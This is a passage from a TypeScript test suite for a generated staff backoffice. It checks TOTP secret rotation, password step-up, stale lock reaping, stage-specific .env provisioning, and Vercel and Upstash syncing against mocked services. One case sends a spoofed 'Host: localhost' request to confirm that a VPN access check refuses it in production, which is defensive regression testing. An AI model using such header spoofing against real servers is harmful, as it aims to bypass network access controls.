            const cgnatViewerMfaMod = (await import(`${pathToFileURL(tempSessionTs).href}?cgnatSessionMfaOk=1`)) as {
              createStaffSessionId: (staffId: string, opts?: { mfaVerified?: boolean }) => string
              disableStaffTotp: (code: string, account?: Record<string, unknown>) => Promise<boolean>
              getStaffAccountByEmail: (email: string) => {
                id: string
                totpEnabled: boolean
                totpSecretHex: string
                recoveryCodeHashes: string[]
              } | null
              getServerBackofficeViewer: (opts?: { vpnReason?: string }) => Promise<{
                authenticated: boolean
                authorized: boolean
                user: { totpOtpAuthUri: string } | null
              }>
            }
            process.env.TEST_BO_SESSION_TOKEN = `test_sid:${cgnatViewerMfaMod.createStaffSessionId('bo_owner_01', { mfaVerified: true })}`
            const coarseViewerWithMfa = await cgnatViewerMfaMod.getServerBackofficeViewer({
              vpnReason: 'tailscale_control_plane_cgnat_asn',
            })
            assert.equal(
              coarseViewerWithMfa.authenticated,
              true,
              'coarse CGNAT admission accepts MFA-verified session when TOTP is enabled'
            )
            assert.equal(
              coarseViewerWithMfa.user?.totpOtpAuthUri,
              '',
              'totpOtpAuthUri must be redacted once totpEnabled is true (CWE-200)'
            )
            // CWE-613: Disabling TOTP must rotate totpSecretHex and emit a new enrollment URI
            const preDisableStaff = cgnatViewerMfaMod.getStaffAccountByEmail('owner@acme.example')!
            const priorTotpHex = preDisableStaff.totpSecretHex
            const priorEnrollUri = exactViewer.user?.totpOtpAuthUri ?? ''
            const disabledOk = await cgnatViewerMfaMod.disableStaffTotp('123456', preDisableStaff)
            assert.equal(disabledOk, true, 'valid live 6-digit code disables TOTP')
            const postDisableStaff = cgnatViewerMfaMod.getStaffAccountByEmail('owner@acme.example')!
            assert.equal(postDisableStaff.totpEnabled, false)
            assert.equal(postDisableStaff.recoveryCodeHashes.length, 0)
            assert.match(postDisableStaff.totpSecretHex, /^[0-9a-f]{40}$/)
            assert.notEqual(
              postDisableStaff.totpSecretHex,
              priorTotpHex,
              'disabling TOTP must rotate totpSecretHex so copied former seeds cannot be reused (CWE-613)'
            )
            const reEnrollViewer = await cgnatViewerMfaMod.getServerBackofficeViewer({
              vpnReason: 'tailscale_control_plane_endpoint',
            })
            assert.ok(reEnrollViewer.user?.totpOtpAuthUri.startsWith('otpauth://totp/'))
            assert.notEqual(
              reEnrollViewer.user?.totpOtpAuthUri,
              priorEnrollUri,
              're-enrollment URI must reflect the rotated TOTP seed'
            )
            // CWE-287: Enabling TOTP when another factor (verified phone) is already enrolled MUST require currentPassword step-up
            const enableTotpMod = cgnatViewerMfaMod as unknown as {
              enableStaffTotp: (
                code: string,
                account?: Record<string, unknown>,
                guard?: { expectedPasswordHash: string; expectedRole: string; currentPassword?: string }
              ) => Promise<string[] | null>
            }
            await assert.rejects(
              () =>
                enableTotpMod.enableStaffTotp('123456', postDisableStaff as unknown as Record<string, unknown>, {
                  expectedPasswordHash: seedOwner.passwordHash,
                  expectedRole: 'superadmin',
                }),
              /ERR_TOTP_STEPUP_PASSWORD_REQUIRED/
            )
            const enabledWithPw = await enableTotpMod.enableStaffTotp(
              '123456',
              postDisableStaff as unknown as Record<string, unknown>,
              {
                expectedPasswordHash: seedOwner.passwordHash,
                expectedRole: 'superadmin',
                currentPassword: 'ValidPassword!123',
              }
            )
            assert.equal(Array.isArray(enabledWithPw) && enabledWithPw.length >= 2, true)
          } finally {
            delete process.env.TEST_BO_SESSION_TOKEN
            process.env.BACKOFFICE_STAFF_STORE_PATH = customStorePath
          }

          // 18c. Stale v2 file lock with expired lease or mismatched host/boot ID is safely reaped via .reap guard
          const lockTestDir = mkdtempSync(join(tmpdir(), 'eggy-core-lock-reap-'))
          try {
            mkdirSync(join(lockTestDir, 'scripts'), { recursive: true })
            const lockBootScript = join(lockTestDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
            writeFileSync(
              lockBootScript,
              boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
                brandName: 'Acme',
                backofficeOrigin: 'https://backoffice.acme.example',
              }),
              'utf8'
            )
            const staleLockFile = join(lockTestDir, '.eggy-backoffice-staff.json.lock')
            // Verify previous runtime reader (PID:timestamp prefix) accepts the new PID:timestamp:v2:... live lock format as active (not stale)
            const liveV2Token = `${process.pid}:${Date.now()}:v2:30000:live-boot:12345:abcdef01`
            const [legacyPidRaw, legacyTsRaw] = liveV2Token.split(':')
            assert.equal(Number.parseInt(legacyPidRaw || '', 10), process.pid)
            assert.ok(Number.parseInt(legacyTsRaw || '', 10) > 0)
            // Live v2 lock from another container/PID namespace within its active lease MUST NOT be reclaimed
            writeFileSync(
              staleLockFile,
              `${process.pid}:${Date.now()}:v2:30000:other-container-live-ns:999999:cafebabe`,
              'utf8'
            )
            assert.throws(() => {
              execFileSync(process.execPath, [lockBootScript, '--email', 'owner@acme.example'], {
                cwd: lockTestDir,
                stdio: 'pipe',
                env: {
                  ...process.env,
                  BACKOFFICE_STAFF_STORE_PATH: join(lockTestDir, '.eggy-backoffice-staff.json'),
                  UPSTASH_REDIS_REST_URL: '',
                  UPSTASH_REDIS_REST_TOKEN: '',
                  RESEND_API_KEY: '',
                },
              })
            }, /Timed out waiting for exclusive lock/)
            assert.match(readFileSync(staleLockFile, 'utf8'), /other-container-live-ns:999999:cafebabe/)

            // Simulate reused live PID (process.pid) from a previous container/boot with expired lease
            writeFileSync(
              staleLockFile,
              `${process.pid}:${Date.now() - 60_000}:v2:30000:previous-container-boot:999999:deadbeef`,
              'utf8'
            )
            execFileSync(process.execPath, [lockBootScript, '--email', 'owner@acme.example'], {
              cwd: lockTestDir,
              stdio: 'pipe',
              env: {
                ...process.env,
                BACKOFFICE_STAFF_STORE_PATH: join(lockTestDir, '.eggy-backoffice-staff.json'),
                UPSTASH_REDIS_REST_URL: '',
                UPSTASH_REDIS_REST_TOKEN: '',
                RESEND_API_KEY: '',
              },
            })
            assert.equal(existsSync(join(lockTestDir, '.eggy-backoffice-staff.json')), true)
            assert.equal(existsSync(staleLockFile), false, 'reaped stale lock must be cleanly released')
            assert.equal(existsSync(`${staleLockFile}.reap`), false, 'reaper guard lock must be cleaned up')
          } finally {
            rmSync(lockTestDir, { recursive: true, force: true })
          }

          // 19. CWE-346: evaluateBackofficeVpnAccess never grants local-interface exemption in production for spoofed Host: localhost
          const vpnModuleSrc = authFiles.find(([p]) => p === 'apps/backoffice/lib/vpn-access.ts')?.[1] || ''
          const tempVpnTs = join(sessDir, 'backoffice-vpn-harness.ts')
          writeFileSync(tempVpnTs, vpnModuleSrc, 'utf8')
          const vpnMod = (await import(pathToFileURL(tempVpnTs).href)) as {
            evaluateBackofficeVpnAccess: (
              req: { url?: string; headers: Record<string, string> },
              env?: Record<string, string | undefined>
            ) => { allowed: boolean; reason: string }
          }
          const spoofedProdVpn = vpnMod.evaluateBackofficeVpnAccess(
            { url: 'http://localhost:3005/login', headers: { host: 'localhost:3005' } },
            { NODE_ENV: 'production', BACKOFFICE_CHECK_LOCAL_VPN_INTERFACES: '1' }
          )
          assert.equal(spoofedProdVpn.allowed, false, 'production must reject spoofed Host: localhost without trusted client IP')
          assert.equal(spoofedProdVpn.reason, 'missing_client_ip')

          // 20. provision-backoffice.mjs --disallow-cgnat-asn reconciles higher-priority apps/backoffice/.env.local across subsequent runs
          const provReconcileDir = mkdtempSync(join(tmpdir(), 'eggy-core-prov-reconcile-'))
          try {
            mkdirSync(join(provReconcileDir, 'scripts'), { recursive: true })
            mkdirSync(join(provReconcileDir, 'apps', 'backoffice'), { recursive: true })
            const provScriptPath = join(provReconcileDir, 'scripts', 'provision-backoffice.mjs')
            writeFileSync(
              provScriptPath,
              boScaffoldMod.buildBackofficeProvisionScriptMjs({
                brandName: 'Acme',
                repoName: 'acme-app',
                backofficeOrigin: 'https://backoffice.acme.example',
              }),
              'utf8'
            )
            const boLocalPath = join(provReconcileDir, 'apps', 'backoffice', '.env.local')
            const boProdLocalPath = join(provReconcileDir, 'apps', 'backoffice', '.env.production.local')
            writeFileSync(boLocalPath, 'BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1\nBACKOFFICE_TAILSCALE_STRICT_EXACT_IP=0\n', 'utf8')
            writeFileSync(boProdLocalPath, 'BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1\nBACKOFFICE_TAILSCALE_STRICT_EXACT_IP=0\nUNRELATED_KEY=keep_me\n', 'utf8')
            const cleanProvEnv = { ...process.env }
            delete cleanProvEnv.BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN
            delete cleanProvEnv.EGGY_BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN
            delete cleanProvEnv.BACKOFFICE_TAILSCALE_STRICT_EXACT_IP
            delete cleanProvEnv.EGGY_BACKOFFICE_TAILSCALE_STRICT_EXACT_IP
            cleanProvEnv.BACKOFFICE_OWNER_PASSWORD_HASH = 'scrypt$16384$8$1$aa$bb'
            execFileSync(
              process.execPath,
              [provScriptPath, '--disallow-cgnat-asn', '--strict-exact-ip', '--no-bootstrap-owner', '--no-vercel', '--json'],
              { cwd: provReconcileDir, stdio: 'pipe', env: cleanProvEnv }
            )
            delete cleanProvEnv.BACKOFFICE_OWNER_PASSWORD_HASH
            execFileSync(
              process.execPath,
              [provScriptPath, '--no-bootstrap-owner', '--no-vercel', '--json'],
              { cwd: provReconcileDir, stdio: 'pipe', env: cleanProvEnv }
            )
            assert.match(readFileSync(boLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0$/m)
            assert.match(readFileSync(boLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1$/m)
            assert.match(readFileSync(boLocalPath, 'utf8'), /^BACKOFFICE_OWNER_PASSWORD_HASH=scrypt\\\$16384\\\$8\\\$1\\\$aa\\\$bb$/m)
            assert.match(readFileSync(boProdLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0$/m)
            assert.match(readFileSync(boProdLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1$/m)
            assert.match(readFileSync(boProdLocalPath, 'utf8'), /^UNRELATED_KEY=keep_me$/m)
            assert.match(readFileSync(join(provReconcileDir, '.env'), 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0$/m)
            assert.match(readFileSync(join(provReconcileDir, '.env'), 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1$/m)
            assert.match(readFileSync(join(provReconcileDir, '.env'), 'utf8'), /^BACKOFFICE_OWNER_PASSWORD_HASH=scrypt\\\$16384\\\$8\\\$1\\\$aa\\\$bb$/m)

            // CWE-863: Separate dev (.env.development.local) vs prod (.env.production.local) VPN settings must remain isolated on normal runs without override flags
            const boDevLocalPath = join(provReconcileDir, 'apps', 'backoffice', '.env.development.local')
            writeFileSync(boDevLocalPath, 'BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1\nBACKOFFICE_TAILSCALE_STRICT_EXACT_IP=0\n', 'utf8')
            writeFileSync(boProdLocalPath, 'BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0\nBACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1\nUNRELATED_KEY=keep_me\n', 'utf8')
            execFileSync(
              process.execPath,
              [provScriptPath, '--no-bootstrap-owner', '--no-vercel', '--json'],
              { cwd: provReconcileDir, stdio: 'pipe', env: cleanProvEnv }
            )
            assert.match(readFileSync(boDevLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=1$/m)
            assert.match(readFileSync(boDevLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=0$/m)
            assert.match(readFileSync(boProdLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0$/m)
            assert.match(readFileSync(boProdLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1$/m)
            assert.match(readFileSync(boLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_ALLOW_CGNAT_ASN=0$/m)
            assert.match(readFileSync(boLocalPath, 'utf8'), /^BACKOFFICE_TAILSCALE_STRICT_EXACT_IP=1$/m)

            // Stage-specific dev/prod credentials must never leak from .env.development.local into shared .env.local or shadow .env.production
            const splitDir = mkdtempSync(join(tmpdir(), 'eggy-core-prov-split-'))
            try {
              mkdirSync(join(splitDir, 'scripts'), { recursive: true })
              mkdirSync(join(splitDir, 'apps', 'backoffice'), { recursive: true })
              const splitProvPath = join(splitDir, 'scripts', 'provision-backoffice.mjs')
              writeFileSync(
                splitProvPath,
                boScaffoldMod.buildBackofficeProvisionScriptMjs({
                  brandName: 'Acme',
                  repoName: 'acme-app',
                  backofficeOrigin: 'https://backoffice.acme.example',
                }),
                'utf8'
              )
              const splitBoDevLocal = join(splitDir, 'apps', 'backoffice', '.env.development.local')
              const splitBoProd = join(splitDir, 'apps', 'backoffice', '.env.production')
              const splitBoLocal = join(splitDir, 'apps', 'backoffice', '.env.local')
              writeFileSync(
                join(splitDir, '.env'),
                'BACKOFFICE_OWNER_EMAIL=root-default@acme.example\n',
                'utf8'
              )
              writeFileSync(
                splitBoDevLocal,
                [
                  'BACKOFFICE_OWNER_EMAIL=dev-owner@acme.example',
                  'BACKOFFICE_OWNER_PASSWORD_HASH=scrypt$16384$8$1$devsalt$devhash',
                ].join('\n') + '\n',
                'utf8'
              )
              writeFileSync(
                splitBoProd,
                [
                  'BACKOFFICE_OWNER_EMAIL=prod-owner@acme.example',
                  'BACKOFFICE_OWNER_PASSWORD_HASH=scrypt$16384$8$1$prodsalt$prodhash',
                ].join('\n') + '\n',
                'utf8'
              )
              const splitEnv = { ...cleanProvEnv }
              delete splitEnv.NODE_ENV
              delete splitEnv.BACKOFFICE_OWNER_EMAIL
              delete splitEnv.BACKOFFICE_SUPERADMIN_EMAILS
              delete splitEnv.BACKOFFICE_OWNER_PASSWORD_HASH
              delete splitEnv.BACKOFFICE_OWNER_TOTP_SECRET_HEX
              delete splitEnv.BACKOFFICE_OWNER_ID
              execFileSync(
                process.execPath,
                [splitProvPath, '--no-bootstrap-owner', '--no-vercel', '--json'],
                { cwd: splitDir, stdio: 'pipe', env: splitEnv }
              )
              const sharedLocalContent = readFileSync(splitBoLocal, 'utf8')
              assert.doesNotMatch(
                sharedLocalContent,
                /dev-owner@acme\.example|root-default@acme\.example|devsalt|devhash/,
                'development-only or root-default credentials must never be copied into shared apps/backoffice/.env.local when .env.production overrides them'
              )
              assert.doesNotMatch(
                sharedLocalContent,
                /^BACKOFFICE_OWNER_EMAIL=/m,
                'shared apps/backoffice/.env.local must not shadow stage-specific BACKOFFICE_OWNER_EMAIL in .env.production'
              )
              assert.doesNotMatch(
                sharedLocalContent,
                /^BACKOFFICE_OWNER_PASSWORD_HASH=/m,
                'shared apps/backoffice/.env.local must not shadow stage-specific BACKOFFICE_OWNER_PASSWORD_HASH in .env.production'
              )

              // Dotenv scalar serialization round-trip preserves secrets both with '#' and without '#' across provisioning runs
              const hashRoundTripDir = mkdtempSync(join(tmpdir(), 'eggy-core-prov-hash-rt-'))
              try {
                mkdirSync(join(hashRoundTripDir, 'scripts'), { recursive: true })
                const rtProvPath = join(hashRoundTripDir, 'scripts', 'provision-backoffice.mjs')
                writeFileSync(
                  rtProvPath,
                  boScaffoldMod.buildBackofficeProvisionScriptMjs({
                    brandName: 'Acme',
                    repoName: 'acme-saas',
                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                for (const secretCandidate of [
                  '0123456789abcdef#0123456789abcdef',
                  '0123456789abcdef0123456789abcdef',
                ]) {
                  rmSync(join(hashRoundTripDir, '.env'), { force: true })
                  execFileSync(
                    process.execPath,
                    [rtProvPath, '--no-bootstrap-owner', '--no-vercel', '--json'],
                    {
                      cwd: hashRoundTripDir,
                      stdio: 'pipe',
                      env: { ...splitEnv, BACKOFFICE_VPN_HEADER_SECRET: secretCandidate },
                    }
                  )
                  const rerunEnv = { ...splitEnv }
                  delete rerunEnv.BACKOFFICE_VPN_HEADER_SECRET
                  execFileSync(
                    process.execPath,
                    [rtProvPath, '--no-bootstrap-owner', '--no-vercel', '--json'],
                    { cwd: hashRoundTripDir, stdio: 'pipe', env: rerunEnv }
                  )
                  const persistedAfterRerun = readFileSync(join(hashRoundTripDir, '.env'), 'utf8')
                  if (secretCandidate.includes('#')) {
                    assert.ok(
                      persistedAfterRerun.includes(
                        `BACKOFFICE_VPN_HEADER_SECRET="${secretCandidate}"`
                      ),
                      'secret containing # must be quoted and preserved verbatim across provisioning reruns'
                    )
                  } else {
                    assert.ok(
                      persistedAfterRerun.includes(
                        `BACKOFFICE_VPN_HEADER_SECRET=${secretCandidate}`
                      ),
                      'secret without # must round-trip unchanged across provisioning reruns'
                    )
                  }
                }
              } finally {
                rmSync(hashRoundTripDir, { recursive: true, force: true })
              }

              // --vercel resolves production owner email BEFORE bootstrapping, derives same-source OAuth pair, and restricts production credentials/values to target=['production']
              const syntheticDevTsSecret = ['tskey', 'client', 'kDevOnlyId', 'devmock'].join('-')
              const syntheticProdTsSecret = ['tskey', 'client', 'kProdOnlyId', 'prodmock'].join('-')
              writeFileSync(
                join(splitDir, '.env'),
                [
                  'BACKOFFICE_OWNER_EMAIL=root-default@acme.example',
                  'BACKOFFICE_TAILSCALE_OAUTH_CLIENT_ID=kDevOnlyId',
                  `BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET=${syntheticDevTsSecret}`,
                ].join('\n') + '\n',
                'utf8'
              )
              writeFileSync(
                splitBoProd,
                [
                  'BACKOFFICE_OWNER_EMAIL=prod-owner@acme.example',
                  'BACKOFFICE_OWNER_PASSWORD_HASH=scrypt$16384$8$1$prodsalt$prodhash',
                  `BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET=${syntheticProdTsSecret}`,
                ].join('\n') + '\n',
                'utf8'
              )
              const splitBootPath = join(splitDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
              writeFileSync(
                splitBootPath,
                boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
                  brandName: 'Acme',
                  backofficeOrigin: 'https://backoffice.acme.example',
                }),
                'utf8'
              )
              const capturedVercelFile = join(splitDir, 'captured-vercel.json')
              const capturedDeletedFile = join(splitDir, 'captured-deleted-vercel.json')
              const vercelFetchPreload = join(splitDir, 'vercel-fetch-mock.mjs')
              writeFileSync(
                vercelFetchPreload,
                [
                  "import { writeFileSync } from 'node:fs'",
                  'const synced = []',
                  'const deleted = []',
                  'globalThis.fetch = async (url, init) => {',
                  "  const u = String(url)",
                  "  const method = String(init?.method || 'GET').toUpperCase()",
                  "  if (u.startsWith('https://api.vercel.com/')) {",
                  "    if (method === 'GET' && u.includes('/v9/projects/') && u.includes('/env')) {",
                  '      const envs = process.env.TEST_CONFLICTING_COMBINED_UPSTASH === "1"',
                  "        ? [{ id: 'env_comb_upstash', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['production', 'preview'] }]",
                  "        : [{ id: 'env_distinct_preview_upstash_url', key: 'UPSTASH_REDIS_REST_URL', type: 'plain', value: 'https://preview-distinct.upstash.io', target: ['preview', 'development'] }, { id: 'env_distinct_preview_upstash_tok', key: 'UPSTASH_REDIS_REST_TOKEN', type: 'sensitive', target: ['preview', 'development'] }, ...synced.map((s, idx) => ({ id: 'env_synced_' + idx, key: s.key, value: s.value, type: s.type, target: s.target }))]",
                  "      return new Response(JSON.stringify({ envs }), { status: 200, headers: { 'content-type': 'application/json' } })",
                  '    }',
                  "    if (method === 'DELETE' && u.includes('/v9/projects/')) {",
                  '      deleted.push(u)',
                  `      writeFileSync(${JSON.stringify(capturedDeletedFile)}, JSON.stringify(deleted), 'utf8')`,
                  "      return new Response(JSON.stringify({ ok: true }), { status: 200, headers: { 'content-type': 'application/json' } })",
                  '    }',
                  "    const body = JSON.parse(String(init?.body || '{}'))",
                  '    synced.push({ key: body.key, value: body.value, type: body.type, target: body.target })',
                  `    writeFileSync(${JSON.stringify(capturedVercelFile)}, JSON.stringify(synced), 'utf8')`,
                  "    return new Response(JSON.stringify({ ok: true, id: 'env_new_' + body.key, created: { id: 'env_new_' + body.key, key: body.key, type: body.type, target: body.target }, envs: [] }), { status: 200, headers: { 'content-type': 'application/json' } })",
                  '  }',
                  "  if (u.includes('/oauth/token')) {",
                  "    return new Response(JSON.stringify({ access_token: 'tok_ts' }), { status: 200, headers: { 'content-type': 'application/json' } })",
                  '  }',
                  "  if (u.includes('/devices')) {",
                  "    return new Response(JSON.stringify({ devices: [] }), { status: 200, headers: { 'content-type': 'application/json' } })",
                  '  }',
                  "  return new Response('{}', { status: 200 })",
                  '}',
                ].join('\n') + '\n',
                'utf8'
              )
              const vercelProvOut = execFileSync(
                process.execPath,
                ['--import', pathToFileURL(vercelFetchPreload).href, splitProvPath, '--vercel', '--json'],
                {
                  cwd: splitDir,
                  encoding: 'utf8',
                  env: {
                    ...splitEnv,
                    VERCEL_TOKEN: 'vtok_split_test',
                    UPSTASH_REDIS_REST_URL: '',
                    UPSTASH_REDIS_REST_TOKEN: '',
                    RESEND_API_KEY: '',
                  },
                }
              )
              const vercelProvSummary = JSON.parse(vercelProvOut.trim()) as {
                ownerEmail?: string
                ownerBootstrapped?: boolean
              }
              assert.equal(vercelProvSummary.ownerBootstrapped, true)
              assert.equal(vercelProvSummary.ownerEmail, 'prod-owner@acme.example')
              const ownerEnvAfterSplitBoot = readFileSync(
                join(splitDir, '.env.backoffice-owner.local'),
                'utf8'
              )
              assert.match(ownerEnvAfterSplitBoot, /^BACKOFFICE_OWNER_EMAIL=prod-owner@acme\.example$/m)
              const bootedHash =
                /^BACKOFFICE_OWNER_PASSWORD_HASH=(.+)$/m.exec(ownerEnvAfterSplitBoot)?.[1]?.trim() || ''
              assert.ok(bootedHash.startsWith('scrypt$'))
              const syncedVercelCalls = JSON.parse(readFileSync(capturedVercelFile, 'utf8')) as Array<{
                key: string
                value: string
                target: string[]
              }>
              const prodHashCalls = syncedVercelCalls.filter((c) => c.key === 'BACKOFFICE_OWNER_PASSWORD_HASH')
              const prodTotpCalls = syncedVercelCalls.filter((c) => c.key === 'BACKOFFICE_OWNER_TOTP_SECRET_HEX')
              assert.equal(prodHashCalls.length, 1, 'BACKOFFICE_OWNER_PASSWORD_HASH must be written ONLY once (production target)')
              assert.deepEqual(prodHashCalls[0]?.target, ['production'])
              assert.equal(prodHashCalls[0]?.value, bootedHash)
              assert.equal(prodTotpCalls.length, 1, 'BACKOFFICE_OWNER_TOTP_SECRET_HEX must be written ONLY once (production target)')
              assert.deepEqual(prodTotpCalls[0]?.target, ['production'])
              const prodClientIdCall = syncedVercelCalls.find(
                (c) => c.key === 'BACKOFFICE_TAILSCALE_OAUTH_CLIENT_ID' && c.target.includes('production')
              )
              assert.equal(
                prodClientIdCall?.value,
                'kProdOnlyId',
                'production OAuth client ID must be derived from .env.production secret rather than inherited from .env dev client ID'
              )
              const previewSecretCall = syncedVercelCalls.find(
                (c) => c.key === 'BACKOFFICE_TAILSCALE_OAUTH_CLIENT_SECRET' && c.target.includes('preview')
              )
              assert.equal(
                previewSecretCall?.value,
                syntheticDevTsSecret,
                'preview/development Vercel sync must NOT receive .env.production secret'
              )
              assert.equal(
                existsSync(capturedDeletedFile),
                false,
                'independently managed distinct non-production Upstash bindings must NOT be deleted when hasDistinctNonProdUpstash is false'
              )
              assert.throws(
                () =>
                  execFileSync(
                    process.execPath,
                    ['--import', pathToFileURL(vercelFetchPreload).href, splitProvPath, '--vercel', '--no-bootstrap-owner', '--json'],
                    {
                      cwd: splitDir,
                      encoding: 'utf8',
                      stdio: 'pipe',
                      env: {
                        ...splitEnv,
                        VERCEL_TOKEN: 'vtok_split_test',
                        UPSTASH_REDIS_REST_URL: '',
                        UPSTASH_REDIS_REST_TOKEN: '',
                        RESEND_API_KEY: '',
                        TEST_CONFLICTING_COMBINED_UPSTASH: '1',
                      },
                    }
                  ),
                /Refusing to leave non-production Vercel targets bound to production or unverified Upstash credentials/
              )

              // --no-vercel local provisioning uses active development precedence (.env.development.local) for bootstrap owner email
              const localDevOnlyDir = mkdtempSync(join(tmpdir(), 'eggy-core-prov-local-dev-'))
              try {
                mkdirSync(join(localDevOnlyDir, 'scripts'), { recursive: true })
                mkdirSync(join(localDevOnlyDir, 'apps', 'backoffice'), { recursive: true })
                writeFileSync(
                  join(localDevOnlyDir, 'scripts', 'provision-backoffice.mjs'),
                  boScaffoldMod.buildBackofficeProvisionScriptMjs({
                    brandName: 'Acme',
                    repoName: 'acme-app',
                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                writeFileSync(
                  join(localDevOnlyDir, 'scripts', 'bootstrap-backoffice-owner.mjs'),
                  boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
                    brandName: 'Acme',
                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                writeFileSync(
                  join(localDevOnlyDir, '.env.development.local'),
                  'BACKOFFICE_OWNER_EMAIL=alice-dev@acme.example\n',
                  'utf8'
                )
                const localDevOut = execFileSync(
                  process.execPath,
                  [join(localDevOnlyDir, 'scripts', 'provision-backoffice.mjs'), '--no-vercel', '--json'],
                  {
                    cwd: localDevOnlyDir,
                    encoding: 'utf8',
                    env: {
                      ...splitEnv,
                      UPSTASH_REDIS_REST_URL: '',
                      UPSTASH_REDIS_REST_TOKEN: '',
                      RESEND_API_KEY: '',
                    },
                  }
                )
                const localDevSummary = JSON.parse(localDevOut.trim()) as { ownerEmail?: string }
                assert.equal(
                  localDevSummary.ownerEmail,
                  'alice-dev@acme.example',
                  '--no-vercel must use .env.development.local owner email matching bootstrap precedence'
                )
              } finally {
                rmSync(localDevOnlyDir, { recursive: true, force: true })
              }

              // Caret '^' paths/rules must fail closed in buildBackendDockerignoreContent and verify-security.mjs
              const { buildBackendDockerignoreContent } = await import('../src/backend-preset.ts')
              assert.throws(
                () =>
                  buildBackendDockerignoreContent({
                    backofficeStaffStorePaths: ['data^/staff.json'],
                    contextRoot: splitDir,
                  }),
                /cannot be safely represented in \.dockerignore/
              )
              const caretDir = mkdtempSync(join(tmpdir(), 'eggy-core-caret-dockerignore-'))
              try {
                mkdirSync(join(caretDir, 'scripts'), { recursive: true })
                const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
                writeFileSync(join(caretDir, 'scripts', 'verify-security.mjs'), buildVerifySecurityScriptMjs(), 'utf8')
                writeFileSync(join(caretDir, 'Dockerfile'), 'FROM node:24-alpine\n', 'utf8')
                writeFileSync(join(caretDir, '.dockerignore'), 'data^/*\n', 'utf8')
                writeFileSync(join(caretDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=data^/staff.json\n', 'utf8')
                assert.throws(() => {
                  execFileSync(process.execPath, [join(caretDir, 'scripts', 'verify-security.mjs')], {
                    cwd: caretDir,
                    encoding: 'utf8',
                    stdio: 'pipe',
                  })
                }, 'caret-bearing BACKOFFICE_STAFF_STORE_PATH / wildcard rule must fail closed')
              } finally {
                rmSync(caretDir, { recursive: true, force: true })
              }

              // Production Upstash bootstrap: persist pending credentials before EVAL, recover on retry, ignore retired bo_owner_01 tombstones, and never leak Upstash-seeded creds into shared .env or apps/backoffice/.env.local
              const upstashBootDir = mkdtempSync(join(tmpdir(), 'eggy-core-upstash-pending-'))
              const upstashState = {
                accounts: {} as Record<string, string>,
                removed: [] as string[],
                revoked: {} as Record<string, string>,
                webauthn: {} as Record<string, string>,
                failEvalOnce: true,
              }
              const { createServer } = await import('node:http')
              const { execFile } = await import('node:child_process')
              const { promisify } = await import('node:util')
              const execFileAsync = promisify(execFile)
              const upstashMockServer = createServer((req, res) => {
                const chunks: Buffer[] = []
                req.on('data', (c) => chunks.push(Buffer.from(c)))
                req.on('end', () => {
                  const rawBody = Buffer.concat(chunks).toString('utf8')
                  res.setHeader('Content-Type', 'application/json')
                  if (req.url === '/pipeline') {
                    res.end(
                      JSON.stringify([
                        { result: Object.entries(upstashState.accounts).flat() },
                        { result: upstashState.removed },
                        { result: Object.entries(upstashState.revoked).flat() },
                        { result: null },
                        { result: Object.entries(upstashState.webauthn).flat() },
                      ])
                    )
                    return
                  }
                  const parsed = JSON.parse(rawBody) as unknown[]
                  if (parsed[0] === 'EVAL') {
                    const payload = String(parsed[8] ?? '')
                    upstashState.accounts.bo_owner_01 = payload
                    if (upstashState.failEvalOnce) {
                      upstashState.failEvalOnce = false
                      res.statusCode = 502
                      res.end(JSON.stringify({ error: 'simulated post-commit gateway timeout' }))
                      return
                    }
                    res.end(JSON.stringify({ result: 'OK' }))
                    return
                  }
                  res.end(JSON.stringify({ result: 'OK' }))
                })
              })
              await new Promise<void>((resolveListen) => upstashMockServer.listen(0, '127.0.0.1', resolveListen))
              const upstashAddr = upstashMockServer.address()
              const upstashUrl = `http://127.0.0.1:${typeof upstashAddr === 'object' && upstashAddr ? upstashAddr.port : 0}`
              try {
                mkdirSync(join(upstashBootDir, 'scripts'), { recursive: true })
                mkdirSync(join(upstashBootDir, 'apps', 'backoffice'), { recursive: true })
                const upstashBootScript = join(upstashBootDir, 'scripts', 'bootstrap-backoffice-owner.mjs')
                const upstashProvScript = join(upstashBootDir, 'scripts', 'provision-backoffice.mjs')
                writeFileSync(
                  upstashBootScript,
                  boScaffoldMod.buildBackofficeOwnerBootstrapScriptMjs({
                    brandName: 'Acme',
                    backofficeOrigin: 'https://backoffice.acme.example',
                  }),
                  'utf8'
                )
                writeFileSync(
                  upstashProvScript,
                  boScaffoldMod.buildBackofficeProvisionScriptMjs({
                    brandName: 'Acme',
                    repoName: 'acme-app',
